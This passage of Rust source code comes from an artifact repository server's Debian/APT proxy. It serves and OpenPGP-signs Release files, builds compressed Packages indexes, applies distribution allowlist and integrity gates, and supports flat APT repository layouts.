) -> Result<Vec<uuid::Uuid>, Response> {
    if repo.repo_type != RepositoryType::Virtual {
        return Ok(vec![repo.id]);
    }
    let members = proxy_helpers::authorized_virtual_members(&state.db, auth, repo.id).await?;
    if members.is_empty() {
        return Err(proxy_helpers::no_accessible_members_response());
    }
    let hosted: Vec<uuid::Uuid> = members
        .into_iter()
        .filter(|m| m.repo_type != RepositoryType::Remote)
        .map(|m| m.id)
        .collect();
    if hosted.is_empty() {
        return Err((StatusCode::NOT_FOUND, "Not found").into_response());
    }
    Ok(hosted)
}

async fn release_file(
    State(state): State<SharedState>,
    Extension(auth): Extension<Option<AuthExtension>>,
    Path((repo_key, distribution)): Path<(String, String)>,
) -> Result<Response, Response> {
    let (proxy, repo) =
        DebianProxy::resolve(&state, auth.as_ref(), &repo_key, &distribution).await?;
    // #2460 P2: deny a distribution outside the operator allowlist before any
    // upstream fetch, gating on the reqwest-normalised path. An allowed
    // distribution passes through unchanged so the P1 signed-Release integrity
    // path stays byte-identical.
    if let Some(base) = repo_remote_upstream(&repo) {
        let filter = load_debian_filter(&state.db, repo.id).await?;
        gate_debian_dists(&filter, base, &distribution, "Release")?;
        refuse_dists_on_flat_repository(&filter, &repo, &repo_key)?;
    }
    // #4619: a failure against an upstream that turns out to be a flat
    // repository answers with the flat sources line instead.
    if let Err(resp) = proxy
        .dists_detecting_change("Release", "text/plain; charset=utf-8", &repo)
        .await
    {
        return Err(suggest_flat_layout_on_failure(&state, &repo, &repo_key, resp).await);
    }

    let (release, _) =
        local_release_content(&state, auth.as_ref(), &repo_key, &distribution).await?;

    Ok(Response::builder()
        .status(StatusCode::OK)
        .header(CONTENT_TYPE, "text/plain; charset=utf-8")
        .body(Body::from(release))
        .unwrap())
}

// ---------------------------------------------------------------------------
// GET /debian/{repo_key}/dists/{distribution}/InRelease
// ---------------------------------------------------------------------------

async fn in_release_file(
    State(state): State<SharedState>,
    Extension(auth): Extension<Option<AuthExtension>>,
    Path((repo_key, distribution)): Path<(String, String)>,
) -> Result<Response, Response> {
    let (proxy, repo) =
        DebianProxy::resolve(&state, auth.as_ref(), &repo_key, &distribution).await?;
    // #2460 P2: deny a distribution outside the operator allowlist (pre-fetch),
    // gating on the reqwest-normalised path.
    if let Some(base) = repo_remote_upstream(&repo) {
        let filter = load_debian_filter(&state.db, repo.id).await?;
        gate_debian_dists(&filter, base, &distribution, "InRelease")?;
        refuse_dists_on_flat_repository(&filter, &repo, &repo_key)?;
    }
    // #4619: a failure against an upstream that turns out to be a flat
    // repository answers with the flat sources line instead.
    if let Err(resp) = proxy
        .dists_detecting_change("InRelease", "text/plain; charset=utf-8", &repo)
        .await
    {
        return Err(suggest_flat_layout_on_failure(&state, &repo, &repo_key, resp).await);
    }

    let (release, repo) =
        local_release_content(&state, auth.as_ref(), &repo_key, &distribution).await?;

    let signing_svc = SigningService::new(state.db.clone(), &state.config.jwt_secret)
        .with_signature_expiry(state.config.signature_expiry_seconds);
    // Resolve the signing key up front so we can both (a) return 404 when
    // none is configured and (b) include the fingerprint in the cache key.
    // The previous `.unwrap_or(release)` fallback silently served unsigned
    // bytes, which is a security footgun (#1236 review).
    let (signers, fingerprint) = release_signers(&signing_svc, repo.id, "InRelease").await?;
    let cache_key =
        signed_release_cache_key(SignedReleaseVariant::InRelease, &release, &fingerprint);

    let body = if let Some(cached) = signed_release_cache_get(&state, &cache_key).await {
        cached
    } else {
        let armored = signing_svc
            .sign_openpgp_cleartext_with_keys(&signers, &release)
            .await
            .map_err(|e| {
                (
                    StatusCode::INTERNAL_SERVER_ERROR,
                    crate::api::handlers::internal_err_message("Failed to sign InRelease", &e),
                )
                    .into_response()
            })?;
        // Best-effort `last_used_at` stamp; we don't fail the request if the
        // audit update errors (the sign already succeeded).
        let _ = signing_svc.mark_key_used(signers[0].id).await;
        let bytes = Bytes::from(armored.into_bytes());
        signed_release_cache_put(&state, &repo_key, &distribution, cache_key, bytes.clone()).await;
        bytes
    };

    Ok(Response::builder()
        .status(StatusCode::OK)
        .header(CONTENT_TYPE, "text/plain; charset=utf-8")
        .header(CONTENT_LENGTH, body.len().to_string())
        .body(Body::from(body))
        .unwrap())
}

// ---------------------------------------------------------------------------
// GET /debian/{repo_key}/dists/{distribution}/Release.gpg
// ---------------------------------------------------------------------------

async fn release_gpg(
    State(state): State<SharedState>,
    Extension(auth): Extension<Option<AuthExtension>>,
    Path((repo_key, distribution)): Path<(String, String)>,
) -> Result<Response, Response> {
    let (proxy, repo) =
        DebianProxy::resolve(&state, auth.as_ref(), &repo_key, &distribution).await?;
    // #2460 P2: deny a distribution outside the operator allowlist (pre-fetch),
    // gating on the reqwest-normalised path.
    if let Some(base) = repo_remote_upstream(&repo) {
        let filter = load_debian_filter(&state.db, repo.id).await?;
        gate_debian_dists(&filter, base, &distribution, "Release.gpg")?;
        refuse_dists_on_flat_repository(&filter, &repo, &repo_key)?;
    }
    // Release.gpg is the detached signature of Release. We do not need
    // revalidation here because the matching Release fetch (called
    // by apt before Release.gpg) already drove epoch invalidation.
    proxy
        .dists("Release.gpg", "application/pgp-signature", &repo)
        .await?;

    let (release, repo) =
        local_release_content(&state, auth.as_ref(), &repo_key, &distribution).await?;

    let signing_svc = SigningService::new(state.db.clone(), &state.config.jwt_secret)
        .with_signature_expiry(state.config.signature_expiry_seconds);
    let (signers, fingerprint) = release_signers(&signing_svc, repo.id, "Release.gpg").await?;
    let cache_key =
        signed_release_cache_key(SignedReleaseVariant::ReleaseGpg, &release, &fingerprint);

    let body = if let Some(cached) = signed_release_cache_get(&state, &cache_key).await {
        cached
    } else {
        let armored = signing_svc
            .sign_openpgp_detached_with_keys(&signers, release.as_bytes())
            .await
            .map_err(|e| {
                (
                    StatusCode::INTERNAL_SERVER_ERROR,
                    crate::api::handlers::internal_err_message("Failed to sign Release.gpg", &e),
                )
                    .into_response()
            })?;
        let _ = signing_svc.mark_key_used(signers[0].id).await;
        let bytes = Bytes::from(armored.into_bytes());
        signed_release_cache_put(&state, &repo_key, &distribution, cache_key, bytes.clone()).await;
        bytes
    };

    Ok(Response::builder()
        .status(StatusCode::OK)
        .header(CONTENT_TYPE, "application/pgp-signature")
        .header(CONTENT_LENGTH, body.len().to_string())
        .body(Body::from(body))
        .unwrap())
}

// ---------------------------------------------------------------------------
// GET /debian/{repo_key}/gpg-key.asc
// ---------------------------------------------------------------------------

async fn gpg_key_asc(
    State(state): State<SharedState>,
    Path(repo_key): Path<String>,
) -> Result<Response, Response> {
    let repo = resolve_debian_repo(&state.db, &repo_key).await?;

    let signing_svc = SigningService::new(state.db.clone(), &state.config.jwt_secret);
    // #1329: during a rotation overlap window this is a keyring holding the
    // new and the previous key, matching the dual-signed InRelease. #5198: any
    // other key type holds an X.509 SPKI PEM, which is not what this route's
    // `application/pgp-keys` claims and which `apt` cannot use, so it gets the
    // same 409 as InRelease rather than a 200 with those bytes.
    let (signers, _) = release_signers(&signing_svc, repo.id, "gpg-key.asc").await?;
    let keyring = openpgp_public_keyring(&signers).map_err(|e| {
        (
            StatusCode::INTERNAL_SERVER_ERROR,
            crate::api::handlers::internal_err_message("Failed to retrieve public key", &e),
        )
            .into_response()
    })?;

    Ok(Response::builder()
        .status(StatusCode::OK)
        .header(CONTENT_TYPE, "application/pgp-keys")
        .body(Body::from(keyring))
        .unwrap())
}

// ---------------------------------------------------------------------------
// GET /debian/{repo_key}/dists/{distribution}/gpg-key.asc
// ---------------------------------------------------------------------------

async fn gpg_key_asc_legacy(
    state: State<SharedState>,
    Path((repo_key, _distribution)): Path<(String, String)>,
) -> Result<Response, Response> {
    gpg_key_asc(state, Path(repo_key)).await
}

// ---------------------------------------------------------------------------
// Shared helpers for Packages index handlers
// ---------------------------------------------------------------------------

/// Strip the `binary-` prefix from an Axum path segment like `binary-amd64`,
/// returning just `amd64`. If the prefix is absent, returns the input unchanged.
fn strip_binary_arch_prefix(binary_arch: &str) -> &str {
    binary_arch.strip_prefix("binary-").unwrap_or(binary_arch)
}

/// Build the dists-relative suffix for a Packages index file.
/// e.g. `("main", "binary-amd64", "gz")` -> `"main/binary-amd64/Packages.gz"`
/// Pass an empty string for `ext` to get the uncompressed path.
fn packages_index_suffix(component: &str, binary_arch: &str, ext: &str) -> String {
    if ext.is_empty() {
        format!("{}/{}/Packages", component, binary_arch)
    } else {
        format!("{}/{}/Packages.{}", component, binary_arch, ext)
    }
}

/// Build a Packages index and compress it with XZ.
fn build_packages_xz(entries: &[PackageEntry]) -> Result<Vec<u8>, io::Error> {
    let text = build_packages_text(entries);
    xz_compress(text.as_bytes())
}

// ---------------------------------------------------------------------------
// GET /debian/{repo_key}/dists/{dist}/{component}/binary-{arch}/Packages
// ---------------------------------------------------------------------------

async fn packages_index(
    State(state): State<SharedState>,
    Extension(auth): Extension<Option<AuthExtension>>,
    Path((repo_key, distribution, component, binary_arch)): Path<(String, String, String, String)>,
) -> Result<Response, Response> {
    let (proxy, repo) =
        DebianProxy::resolve(&state, auth.as_ref(), &repo_key, &distribution).await?;
    let packages_suffix = packages_index_suffix(&component, &binary_arch, "");
    proxy
        .dists(&packages_suffix, "text/plain; charset=utf-8", &repo)
        .await?;

    let arch = strip_binary_arch_prefix(&binary_arch);

    let sources = index_source_repos(&state, auth.as_ref(), &repo).await?;
    let entries = fetch_package_entries(&state.db, &sources, &component, arch).await?;
    let text = build_packages_text(&entries);

    Ok(Response::builder()
        .status(StatusCode::OK)
        .header(CONTENT_TYPE, "text/plain; charset=utf-8")
        .header(CONTENT_LENGTH, text.len().to_string())
        .body(Body::from(text))
        .unwrap())
}

// ---------------------------------------------------------------------------
// GET /debian/{repo_key}/dists/{dist}/{component}/binary-{arch}/Packages.gz
// ---------------------------------------------------------------------------

async fn packages_index_gz(
    State(state): State<SharedState>,
    Extension(auth): Extension<Option<AuthExtension>>,
    Path((repo_key, distribution, component, binary_arch)): Path<(String, String, String, String)>,
) -> Result<Response, Response> {
    let (proxy, repo) =
        DebianProxy::resolve(&state, auth.as_ref(), &repo_key, &distribution).await?;
    let packages_gz_suffix = packages_index_suffix(&component, &binary_arch, "gz");
    proxy
        .dists(&packages_gz_suffix, "application/gzip", &repo)
        .await?;

    let arch = strip_binary_arch_prefix(&binary_arch);

    let sources = index_source_repos(&state, auth.as_ref(), &repo).await?;
    let entries = fetch_package_entries(&state.db, &sources, &component, arch).await?;
    let text = build_packages_text(&entries);

    let compressed = gzip_compress(text.as_bytes()).map_err(|e| {
        (
            StatusCode::INTERNAL_SERVER_ERROR,
            format!("Compression error: {}", e),
        )
            .into_response()
    })?;

    Ok(Response::builder()
        .status(StatusCode::OK)
        .header(CONTENT_TYPE, "application/gzip")
        .header(CONTENT_LENGTH, compressed.len().to_string())
        .body(Body::from(compressed))
        .unwrap())
}

// ---------------------------------------------------------------------------
// GET /debian/{repo_key}/dists/{dist}/{component}/binary-{arch}/Packages.xz
// ---------------------------------------------------------------------------

async fn packages_index_xz(
    State(state): State<SharedState>,
    Extension(auth): Extension<Option<AuthExtension>>,
    Path((repo_key, distribution, component, binary_arch)): Path<(String, String, String, String)>,
) -> Result<Response, Response> {
    let (proxy, repo) =
        DebianProxy::resolve(&state, auth.as_ref(), &repo_key, &distribution).await?;
    let packages_xz_suffix = packages_index_suffix(&component, &binary_arch, "xz");
    proxy
        .dists(&packages_xz_suffix, "application/x-xz", &repo)
        .await?;

    let arch = strip_binary_arch_prefix(&binary_arch);

    let sources = index_source_repos(&state, auth.as_ref(), &repo).await?;
    let entries = fetch_package_entries(&state.db, &sources, &component, arch).await?;

    let compressed = build_packages_xz(&entries).map_err(|e| {
        (
            StatusCode::INTERNAL_SERVER_ERROR,
            format!("XZ compression error: {}", e),
        )
            .into_response()
    })?;

    Ok(Response::builder()
        .status(StatusCode::OK)
        .header(CONTENT_TYPE, "application/x-xz")
        .header(CONTENT_LENGTH, compressed.len().to_string())
        .body(Body::from(compressed))
        .unwrap())
}

// ---------------------------------------------------------------------------
// GET /debian/{repo_key}/dists/{distribution}/*dists_path -- Dispatcher
// ---------------------------------------------------------------------------

/// Result of parsing a `dists/{distribution}/*dists_path` sub-path to see
/// whether it targets a Packages index.
struct PackagesRequest {
    component: String,
    binary_arch: String,
    ext: PackagesExt,
}

enum PackagesExt {
    Plain,
    Gz,
    Xz,
}

/// Recognise `{component}/binary-{arch}/Packages{,.gz,.xz}` inside the
/// wildcard path. Returns None for any other shape so the caller can fall
/// through to the upstream proxy.
fn parse_packages_request(dists_path: &str) -> Option<PackagesRequest> {
    let segments: Vec<&str> = dists_path.split('/').collect();
    if segments.len() != 3 || !segments[1].starts_with("binary-") {
        return None;
    }
    let ext = match segments[2] {
        "Packages" => PackagesExt::Plain,
        "Packages.gz" => PackagesExt::Gz,
        "Packages.xz" => PackagesExt::Xz,
        _ => return None,
    };
    Some(PackagesRequest {
        component: segments[0].to_string(),
        binary_arch: segments[1].to_string(),
        ext,
    })
}

/// Single entry point for all `dists/{distribution}/...` requests after
/// the static Release/InRelease/Release.gpg/gpg-key.asc routes. Dispatches
/// `{component}/binary-{arch}/Packages{,.gz,.xz}` to the matching Packages
/// handler and forwards everything else to the upstream proxy catch-all.
async fn dists_dispatch(
    state: State<SharedState>,
    auth: Extension<Option<AuthExtension>>,
    Path((repo_key, distribution, dists_path)): Path<(String, String, String)>,
    ctx: crate::api::middleware::download_telemetry::DownloadContext,
) -> Result<Response, Response> {
    if let Some(req) = parse_packages_request(&dists_path) {
        // #2460 P2: gate the Packages index on the reqwest-normalised path so a
        // dist/component/arch escape cannot split the gate from the fetch. An
        // empty filter (default) permits everything. Non-Packages shapes fall
        // through to the catch-all, which applies the same normalised gate.
        let repo = resolve_debian_repo(&state.0.db, &repo_key).await?;
        if let Some(base) = repo_remote_upstream(&repo) {
            let filter = load_debian_filter(&state.0.db, repo.id).await?;
            gate_debian_dists(&filter, base, &distribution, &dists_path)?;
            refuse_dists_on_flat_repository(&filter, &repo, &repo_key)?;
        }

        let path = Path((repo_key, distribution, req.component, req.binary_arch));
        return match req.ext {
            PackagesExt::Plain => packages_index(state, auth, path).await,
            PackagesExt::Gz => packages_index_gz(state, auth, path).await,
            PackagesExt::Xz => packages_index_xz(state, auth, path).await,
        };
    }
    dists_proxy_catchall(state, auth, Path((repo_key, distribution, dists_path)), ctx).await
}

/// Catch-all handler for dists metadata that does not have a dedicated route.
/// This covers files like `i18n/Translation-en.xz`, `i18n/Translation-en.gz`,
/// `Sources`, `Sources.gz`, `Sources.xz`, and other index files that upstream
/// Debian mirrors serve under `dists/`.
///
/// For remote repositories the file is fetched from upstream and returned
/// directly. For hosted repositories the handler returns 404 because these
/// metadata files are generated on-the-fly only through the dedicated routes.
async fn dists_proxy_catchall(
    State(state): State<SharedState>,
    Extension(auth): Extension<Option<AuthExtension>>,
    Path((repo_key, distribution, dists_path)): Path<(String, String, String)>,
    ctx: crate::api::middleware::download_telemetry::DownloadContext,
) -> Result<Response, Response> {
    let repo = resolve_debian_repo(&state.db, &repo_key).await?;
    // #4365 item 3, as on the pool route.
    reject_ambiguous_debian_segments(&repo, &[&distribution, &dists_path])?;

    // #2460 P2: pre-fetch allowlist gate for catch-all dists metadata
    // (i18n/Translation, Sources, dep11, Contents, ...), gating on the exact
    // reqwest-normalised path. Gates the distribution, the component when the
    // path is component-scoped, and the architecture when the metadata is
    // arch-scoped (Contents-<arch>, dep11 Components-<arch>, binary-<arch>).
    // by-hash requests carry the arch in the content hash, not the path, so a
    // second pass cross-references the requested SHA-256 against the signed
    // Release. An empty filter permits everything.
    if let Some(base) = repo_remote_upstream(&repo) {
        let filter = load_debian_filter(&state.db, repo.id).await?;
        gate_debian_dists(&filter, base, &distribution, &dists_path)?;
        refuse_dists_on_flat_repository(&filter, &repo, &repo_key)?;
        if let Some(proxy) = state.proxy_service.as_deref() {
            enforce_by_hash_arch(
                proxy,
                repo.id,
                &repo_key,
                base,
                &filter,
                &distribution,
                &dists_path,
            )
            .await?;
        }
    }

    let upstream_path = format!("dists/{}/{}", distribution, dists_path);

    // #4111: a binary package under `dists/` (#3596) goes through the gate
    // when the repository, or a Virtual's member, scans on proxy.
    if dists_path_is_package_content(&dists_path) {
        if let Some(served) = serve_scanned_deb_download(
            &state,
            auth.as_ref(),
            &repo,
            DebPackageRoute::Dists {
                distribution: &distribution,
                dists_path: &dists_path,
            },
            &ctx,
        )
        .await?
        {
            return served;
        }
    }

    // Virtual repos: walk Remote members in priority order so a Virtual
    // APT repo can serve i18n / Translation / dep11 / Sources etc. just
    // like Release/Packages handlers (#1147).
    if repo.repo_type == RepositoryType::Virtual {
        let resp = try_virtual_dists(
            &state,
            auth.as_ref(),
            repo.id,
            &repo_key,
            &distribution,
            &upstream_path,
            "text/plain; charset=utf-8",
        )
        .await?;
        return resp.ok_or_else(|| (StatusCode::NOT_FOUND, "Not found").into_response());
    }

    if repo.repo_type != RepositoryType::Remote {
        return Err((StatusCode::NOT_FOUND, "Not found").into_response());
    }

    let (upstream_url, proxy) = match (&repo.upstream_url, &state.proxy_service) {
        (Some(u), Some(p)) => (u, p),
        _ => return Err((StatusCode::NOT_FOUND, "Not found").into_response()),
    };

    // Epoch-based lazy invalidation for mutable dists/ paths.
    // Immutable paths (by-hash) are skipped by maybe_invalidate_by_epoch.
    maybe_invalidate_by_epoch(proxy, &repo_key, &distribution, &upstream_path).await;

    // #3596: a `.deb` living UNDER `dists/` is package CONTENT, not an index.
    // Not every APT repository uses the `pool/` layout — Proxmox and other
    // vendor mirrors publish the binaries next to their Packages index, at
    // `dists/{dist}/{component}/binary-{arch}/{pkg}.deb` — and those requests
    // land here, on the catch-all, because they are not one of the
    // `Packages{,.gz,.xz}` shapes `parse_packages_request` recognises. The
    // buffered read below is deliberately bounded at LARGE_METADATA_MAX_BYTES
    // (128 MiB) because everything else on this path is an index that gets
    // parsed, rewritten and checksum-verified in process; a 220 MiB firmware
    // package tripped that ceiling and 502'd. Route package content onto the
    // same streaming primitive the `pool/` download and the sibling formats
    // (npm tarballs, Cargo crates, OCI layers) already use, so the body is
    // teed to the client and the proxy cache without ever being buffered
    // (#895 / #1608 Core Invariant (1)). Raising the ceiling is NOT the fix:
    // it would put 128 MiB+ per concurrent download on the heap.
    //
    // Everything above this point — the P2 allowlist gate, the by-hash arch
    // cross-check, epoch invalidation — still runs, and the cache key is
    // unchanged, so a package cached by the buffered path stays addressable.
    // The cache commit is NOT digest-gated the way `pool_download` is (#2459
    // Tier B): the buffered path this replaces did no digest gating either,
    // and Tier B resolves a `.deb`'s expected SHA-256 from the Packages
    // `Filename:` field, which for this layout is a `dists/` path rather than
    // the `pool/` path the resolver is written against.
    if dists_path_is_package_content(&dists_path) {
        let response = proxy_helpers::proxy_fetch_streaming_with_format(
            proxy,
            repo.id,
            &repo_key,
            upstream_url,
            &upstream_path,
            DEBIAN_BINARY_CONTENT_TYPE,
            RepositoryFormat::Debian,
            ctx.is_head,
        )
        .await?;
        // #3446: count the proxied package. `upstream_path` is also the
        // proxy-cache key the fetch commits under, so the recorded
        // (repo, path) matches the catalog row the artifact listing reads.
        proxy_helpers::record_proxy_download(&state, repo.id, &repo_key, &upstream_path, &ctx)
            .await;
        return Ok(response);
    }

    // Use a Debian-format repo so the cache TTL classifier sees the real
    // format: by-hash paths under dists/ classify as Immutable (10-year
    // TTL), while ordinary dists/ index files (Packages, Sources,
    // Translation, etc.) stay Mutable (5-min TTL).
    let proxy_repo = proxy_helpers::build_remote_repo_with_format(
        repo.id,
        &repo_key,
        upstream_url,
        RepositoryFormat::Debian,
    );
    let (content, upstream_ct) = proxy
        .fetch_artifact_capped(
            &proxy_repo,
            &upstream_path,
            proxy_helpers::LARGE_METADATA_MAX_BYTES,
        )
        .await
        .map_err(map_proxy_err)?;
    // #2459 Tier A: reject an index the signed Release does not vouch for.
    enforce_dists_integrity(
        proxy,
        repo.id,
        &repo_key,
        upstream_url,
        &distribution,
        &upstream_path,
        &dists_path,
        &content,
    )
    .await?;

    let content_type = upstream_ct.unwrap_or_else(|| content_type_for_dists_path(&dists_path));

    Ok(Response::builder()
        .status(StatusCode::OK)
        .header(CONTENT_TYPE, content_type)
        .header(CONTENT_LENGTH, content.len().to_string())
        .body(Body::from(content))
        .unwrap())
}

/// True when a `dists/`-relative path names Debian package CONTENT rather than
/// an index/metadata document (#3596).
///
/// This is the routing decision for [`dists_proxy_catchall`]: metadata
/// (`Release`, `Packages*`, `Sources*`, `Translation-*`, `Contents-*`, dep11,
/// `by-hash/...`) is parsed, verified against the signed Release and rewritten
/// in process, so it legitimately takes the size-bounded buffered path;
/// package content must stream. Binary packages are the only content APT
/// fetches by a `Filename:` that can point under `dists/`, and they are always
/// named by extension: `.deb`, `.udeb` (installer micro-packages) and `.ddeb`
/// (Ubuntu debug symbols). Source artifacts (`.dsc`, `.orig.tar.*`) are only
/// ever published under `pool/`, which has its own streaming route.
///
/// The ending counts in any case and in any segment: an upstream may answer
/// `x.DEB` or `x.deb/Release` with the package, and as an index either would
/// be served past the scan gate.
///
/// Pure so the decision is unit-testable without an upstream or a database.
fn dists_path_is_package_content(dists_path: &str) -> bool {
    crate::services::proxy_service::path_names_package(dists_path, &[".deb", ".udeb", ".ddeb"])
}

/// Infer a reasonable content-type from the file extension when the upstream
/// response does not include one. Covers the common Debian index
/// compressions and the uncompressed fallback.
fn content_type_for_dists_path(path: &str) -> String {
    if path.ends_with(".xz") {
        "application/x-xz".to_string()
    } else if path.ends_with(".gz") {
        "application/gzip".to_string()
    } else if path.ends_with(".bz2") {
        "application/x-bzip2".to_string()
    } else if path.ends_with(".lz4") {
        "application/x-lz4".to_string()
    } else if path.ends_with(".zst") || path.ends_with(".zstd") {
        "application/zstd".to_string()
    } else {
        "text/plain; charset=utf-8".to_string()
    }
}

// ---------------------------------------------------------------------------
// XZ compression helper
// ---------------------------------------------------------------------------

/// Compress data using XZ/LZMA2.
fn xz_compress(data: &[u8]) -> Result<Vec<u8>, io::Error> {
    let mut encoder = xz2::write::XzEncoder::new(Vec::new(), 6);
    encoder.write_all(data)?;
    encoder.finish()
}

// ---------------------------------------------------------------------------
// Flat repositories (#4619): `deb <uri> /`
//
// A flat repository has no `dists/<suite>/` tree: `InRelease`, `Release`,
// `Release.gpg` and `Packages{,.gz,.xz}` sit at the URI apt is given (or under
// an exact-path suite directory, `deb <uri> sub/`), and each package is
// fetched from `<uri>/<Filename>`. pkgs.k8s.io and the openSUSE Build Service
// publish this way, so a remote that only spoke `dists/<suite>` could not
// mirror them: `GET /debian/<repo>/InRelease` was a 404 and
// `/dists/stable/InRelease` a 502 (the CDN 403s a `dists/` path).
//
// The flat routes give these upstreams the same treatment as the suite layout:
// the upstream `InRelease`/`Release`/`Release.gpg` are served byte-for-byte
// (apt keeps verifying against the publisher's key), the release documents
// revalidate on the 5-minute TTL with conditional requests and drive the
// release epoch that lazily invalidates the indices next to them, every index
// is checked against the signed `Release` before it is served (#2459 Tier A),
// and a package is cached only when its body matches the SHA-256 the cached
// `Packages` records for it (Tier B).
//
// Which layout a repository speaks is the client's choice, made in its
// sources line, so no probe decides it up front. `debian.flat_repository =
// true` declares the repository flat explicitly: its `dists/` routes then
// answer 404 with the sources line to use instead of contacting upstream.
// Left false (the default), both layouts are served, and a `dists/` request
// that fails against an upstream which turns out to be flat answers 404 with
// the same hint. Either decision is logged once per repository.
// ---------------------------------------------------------------------------

/// Pseudo distribution under which a flat repository's release epoch (#1147)
/// is recorded. A flat upstream has no `dists/` tree, so this cannot collide
/// with a real suite's epoch sidecar.
const FLAT_EPOCH_DISTRIBUTION: &str = "__flat__";

/// What a flat-layout request names. Anything else is refused before the
/// upstream is contacted, so the flat routes do not turn the remote into a
/// general-purpose proxy of the upstream host.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum FlatRequestKind {
    /// `InRelease` or `Release`: revalidated, drives the release epoch.
    ReleaseDocument,
    /// `Release.gpg`: the detached signature, served as fetched.
    ReleaseSignature,
    /// An index apt reads from a flat repository (`Packages*`, `Sources*`,
    /// `Translation-*`, or a `by-hash/` entry): verified against `Release`.
    Index,
    /// A binary package (`.deb`, `.udeb`, `.ddeb`): streamed, Tier B gated.
    Package,
}

/// Classify a (normalised) flat-layout path, or `None` for a path that is not
/// part of an APT flat repository.
fn classify_flat_path(path: &str) -> Option<FlatRequestKind> {
    if path.is_empty() || path.starts_with("dists/") {
        return None;
    }
    if by_hash_sha256(path).is_some() {
        return Some(FlatRequestKind::Index);
    }
    let leaf = path.rsplit('/').next().unwrap_or(path);
    match leaf {
        "InRelease" | "Release" => return Some(FlatRequestKind::ReleaseDocument),
        "Release.gpg" => return Some(FlatRequestKind::ReleaseSignature),
        _ => {}
    }
    if dists_path_is_package_content(path) {
        return Some(FlatRequestKind::Package);
    }
    let base = strip_index_compression_suffix(leaf);
    let base = base.strip_suffix(".lzma").unwrap_or(base);
    if base == "Packages" || base == "Sources" || base.starts_with("Translation-") {
        return Some(FlatRequestKind::Index);
    }
    None
}

/// The exact-path suite directory a flat index or release document belongs
/// to: `""` for `deb <uri> /`, `sub` for `deb <uri> sub/`. A `by-hash/` entry
/// belongs to the directory holding the `by-hash` tree.
fn flat_suite_dir(path: &str) -> &str {
    if let Some(idx) = path.find("by-hash/") {
        return path[..idx].trim_end_matches('/');
    }
    match path.rfind('/') {
        Some(i) => &path[..i],
        None => "",
    }
}

/// `path` relative to its suite directory: the name the suite's signed
/// `Release` lists it under.
fn flat_release_relative<'p>(path: &'p str, suite_dir: &str) -> &'p str {
    if suite_dir.is_empty() {
        return path;
    }
    path.strip_prefix(suite_dir)
        .map(|rest| rest.trim_start_matches('/'))
        .unwrap_or(path)
}

/// The path of a release document in a flat suite directory.
fn flat_release_path(suite_dir: &str, name: &str) -> String {
    if suite_dir.is_empty() {
        name.to_string()
    } else {
        format!("{suite_dir}/{name}")
    }
}

/// Gate a flat-layout request on the repository's #2460 filter and return the
/// reqwest-normalised path that will be fetched, with its kind.
///
/// A flat repository has no distribution or component. Its suite is `/` in
/// apt's terms, so a distribution allowlist that does not name `/` (or `*`)
/// keeps it out, and the component allowlist has nothing to apply to. A
/// package is gated on the architecture in its filename, failing closed under
/// an architecture allowlist when the filename does not yield one, exactly as
/// the `pool/` route does.
#[allow(clippy::result_large_err)]
fn gate_flat_request(
    filter: &DebianRepositoryConfig,
    base_url: &str,
    raw_path: &str,
) -> Result<(String, FlatRequestKind), Response> {
    let path = normalized_debian_relpath(base_url, raw_path, filter.allow_encoded_separators)?;
    let kind = classify_flat_path(&path).ok_or_else(|| debian_filter_denied("path", &path))?;
    debian_filter_decision(filter, Some("/"), None, None)?;
    if kind == FlatRequestKind::Package && !filter.architectures.is_empty() {
        let filename = path.rsplit('/').next().unwrap_or(&path);
        let decoded = decode_to_fixpoint(filename).unwrap_or_else(|| filename.to_string());
        match parse_deb_filename(&decoded).map(|d| d.arch) {
            Some(arch) => debian_filter_decision(filter, None, None, Some(&arch))?,
            None => return Err(debian_filter_denied("architecture", filename)),
        }
    }
    Ok((path, kind))
}

/// Repositories whose layout decision has already been logged by this
/// process, keyed by (repository, decision).
fn flat_layout_logged(
) -> &'static std::sync::Mutex<std::collections::HashSet<(uuid::Uuid, &'static str)>> {
    static LOGGED: std::sync::OnceLock<
        std::sync::Mutex<std::collections::HashSet<(uuid::Uuid, &'static str)>>,
    > = std::sync::OnceLock::new();
    LOGGED.get_or_init(Default::default)
}

/// Whether `decision` is logged for the first time for this repository.
fn first_flat_layout_decision(repo_id: uuid::Uuid, decision: &'static str) -> bool {
    flat_layout_logged()
        .lock()
        .map(|mut seen| seen.insert((repo_id, decision)))
        .unwrap_or(false)
}

/// Why a repository is answering in the flat layout, for the decision log.
fn flat_layout_reason(filter: &DebianRepositoryConfig) -> &'static str {
    if filter.flat_repository {
        "configured: debian.flat_repository = true"
    } else {
        "auto-detected: apt requested the flat (exact-path suite) layout"
    }
}

/// The 404 body that tells an operator which sources line a flat upstream
/// needs.
fn flat_layout_hint(repo_key: &str) -> Response {
    (
        StatusCode::NOT_FOUND,
        format!(
            "Repository '{repo_key}' mirrors a flat APT repository (no dists/ tree). \
             Use the flat sources form, e.g. \
             `deb [signed-by=<publisher key>] <base URL>/debian/{repo_key}/ /`"
        ),
    )
        .into_response()
}

/// `debian.flat_repository = true`: refuse a `dists/` request before any
/// upstream fetch, with the sources line to use instead.
#[allow(clippy::result_large_err)]
fn refuse_dists_on_flat_repository(
    filter: &DebianRepositoryConfig,
    repo: &RepoInfo,
    repo_key: &str,
) -> Result<(), Response> {
    if !filter.flat_repository {
        return Ok(());
    }
    if first_flat_layout_decision(repo.id, "dists-refused") {
        tracing::info!(
            repo_key = %repo_key,
            "debian remote is configured flat (debian.flat_repository = true); \
             answering dists/ requests with 404 and the flat sources line (#4619)"
        );
    }
    Err(flat_layout_hint(repo_key))
}

/// Auto-detection for a `dists/` release request that failed upstream: when
/// the upstream serves a flat repository at its root instead, log that
/// decision and answer 404 with the flat sources line rather than the bare
/// 404/502. Any other response, including a success, is returned unchanged.
async fn suggest_flat_layout_on_failure(
    state: &SharedState,
    repo: &RepoInfo,
    repo_key: &str,
    response: Response,
) -> Response {
    let status = response.status();
    if repo.repo_type != RepositoryType::Remote
        || !(status == StatusCode::NOT_FOUND || status == StatusCode::BAD_GATEWAY)
    {
        return response;
    }
    let (Some(upstream_url), Some(proxy)) = (&repo.upstream_url, &state.proxy_service) else {
        return response;
    };
    let pseudo_repo = proxy_helpers::build_remote_repo(repo.id, repo_key, upstream_url);
    for name in ["InRelease", "Release"] {
        if proxy
            .fetch_dists_with_revalidation(
                &pseudo_repo,
                name,
                FLAT_EPOCH_DISTRIBUTION,
                DEFAULT_DISTS_INDEX_TTL_SECS,
            )
            .await
            .is_ok()
        {
